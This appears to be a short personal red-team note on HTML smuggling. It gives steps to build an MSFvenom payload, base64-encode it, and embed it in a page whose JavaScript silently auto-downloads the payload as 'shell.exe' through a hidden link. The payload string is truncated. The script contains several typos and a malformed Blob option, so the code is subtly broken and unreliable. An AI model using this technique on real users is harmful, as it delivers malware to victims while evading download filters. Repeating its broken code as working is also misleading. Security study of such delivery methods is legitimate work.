---
tags:
  - web
  - security
---
### [[HTML Smuggling]] Auto Download
1. Generate payload with [[MSFvenom]]
2. Encode with base64
3. Insert into payload
```
<script>
function base64ToArrayBuffer(base64) {
	var bin_str = window.atob(base64);
	var len = bin_str.length;
	var bytes = new Uint8Array(len);
	for (var i = 0; i < len; i++) {
		byes[i] = binary_String.charCodeAt(i);
	}
	return bytes.buffer;
}
var file = '/EiD5F129D.....'
var data = base64ToArrayBuffer(file);
var blob = new Blob([data], [type: 'octet/stream]);
var filename = 'shell.exe';
var a = doument.createElement('a');
document.body.appendChild(a);
a.style='display:none';
var url = window.URL.createObjectURL(blob);
a.href=url;
a.download=fileName;
a.click()
window.URL.revokeObjectURL(url);
</script>
```